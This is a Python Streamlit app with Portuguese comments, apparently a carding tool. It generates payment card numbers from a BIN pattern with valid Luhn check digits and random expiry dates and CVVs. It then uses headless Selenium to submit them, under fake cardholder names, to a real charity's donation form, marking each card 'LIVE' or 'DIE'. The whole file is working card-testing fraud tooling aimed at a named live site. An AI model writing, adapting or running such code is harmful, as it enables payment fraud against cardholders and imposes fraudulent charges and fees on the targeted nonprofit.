import streamlit as st
import random
import time
import base64
from faker import Faker
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC

# Configuração
st.set_page_config(page_title="Checker REAL - SeaTurtle", page_icon="🐢", layout="wide")
fake = Faker('en_US')

st.title("🐢 Checker Real - Modo Diagnóstico")

# --- FUNÇÕES DE GERAÇÃO ---
def get_luhn(parcial):
    soma = 0
    for i, d in enumerate(parcial[::-1]):
        n = int(d)
        if i % 2 == 0:
            n *= 2
            if n > 9: n -= 9
        soma += n
    return str((soma * 9) % 10)

def processar_entrada(entrada):
    partes = entrada.split('|')
    base = partes[0].replace('x', '').replace('X', '')[:12]
    m = partes[1] if len(partes) > 1 else f"{random.randint(1,12):02d}"
    a = partes[2] if len(partes) > 2 else str(random.randint(2025,2028))
    c = partes[3] if len(partes) > 3 else str(random.randint(100,999))
    
    faltam = 15 - len(base)
    num_parcial = base + ''.join([str(random.randint(0,9)) for _ in range(faltam)])
    return num_parcial + get_luhn(num_parcial), m, a, c

def get_driver():
    chrome_options = Options()
    chrome_options.add_argument("--headless")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.binary_location = "/usr/bin/chromium"
    service = Service("/usr/bin/chromedriver")
    return webdriver.Chrome(service=service, options=chrome_options)

# --- MOTOR DE CHECAGEM COM IFRAMES ---
def checar_no_seaturtle(cc, mes, ano, cvv):
    driver = None
    try:
        driver = get_driver()
        driver.get("https://www.seaturtle.org/payform.shtml")
        
        # Espera o carregamento inicial
        time.sleep(5)
        
        # Tenta encontrar o campo de cartão na página principal ou em iframes
        encontrado = False
        # Lista de possíveis nomes de campos de cartão usados por gateways
        card_selectors = ["x_card_num", "card_number", "cc_number", "cardNumber"]
        
        # 1. Tenta na página principal
        for selector in card_selectors:
            if len(driver.find_elements(By.NAME, selector)) > 0:
                driver.find_element(By.NAME, selector).send_keys(cc)
                encontrado = True
                break
        
        # 2. Se não achou, procura em todos os iFrames
        if not encontrado:
            iframes = driver.find_elements(By.TAG_NAME, "iframe")
            for frame in iframes:
                driver.switch_to.frame(frame)
                for selector in card_selectors:
                    if len(driver.find_elements(By.NAME, selector)) > 0:
                        driver.find_element(By.NAME, selector).send_keys(cc)
                        encontrado = True
                        break
                if encontrado: break
                driver.switch_to.default_content()

        if not encontrado:
            # Se ainda não achou, tira print para a gente ver o que tem na tela
            screenshot = driver.get_screenshot_as_base64()
            return "ERRO", "Campos não encontrados", screenshot

        # Preenche os outros campos (CVV e Data) usando busca flexível
        driver.find_element(By.NAME, "x_exp_date").send_keys(f"{mes}{ano[-2:]}")
        driver.find_element(By.NAME, "x_card_code").send_keys(cvv)
        
        # Tenta preencher nome se existir
        try:
            driver.find_element(By.NAME, "x_first_name").send_keys(fake.first_name())
            driver.find_element(By.NAME, "x_last_name").send_keys(fake.last_name())
        except: pass

        # Clica no botão de enviar/pagar
        botoes = driver.find_elements(By.XPATH, "//input[@type='submit'] | //button[@type='submit'] | //button[contains(text(), 'Donate')] | //button[contains(text(), 'Pay')]")
        if botoes:
            botoes[0].click()
        
        time.sleep(8) # Espera o banco responder
        
        resultado = driver.page_source.lower()
        if "approved" in resultado or "thank you" in resultado:
            return "LIVE", "Aprovado com Sucesso!", None
        else:
            return "DIE", "Recusado pelo banco ou erro no formulário", None

    except Exception as e:
        return "ERRO", str(e)[:100], None
    finally:
        if driver:
            driver.quit()

# --- INTERFACE ---
input_db = st.text_area("Matriz/Cartão:", placeholder="554473xxxxxxxxxx|07|2029|xxx")
if st.button("🚀 TESTAR COM DIAGNÓSTICO"):
    if input_db:
        cc, m, a, c = processar_entrada(input_db)
        full = f"{cc}|{m}|{a}|{c}"
        
        with st.spinner("Navegador real trabalhando... aguarde uns 20 segundos"):
            status, msg, print_tela = checar_no_seaturtle(cc, m, a, c)
        
        if status == "LIVE":
            st.success(f"[LIVE] {full}")
        elif status == "DIE":
            st.error(f"[DIE] {full} - {msg}")
        else:
            st.warning(f"[ERRO] {full} - {msg}")
            if print_tela:
                st.image(base64.b64decode(print_tela), caption="O que o robô viu no site")
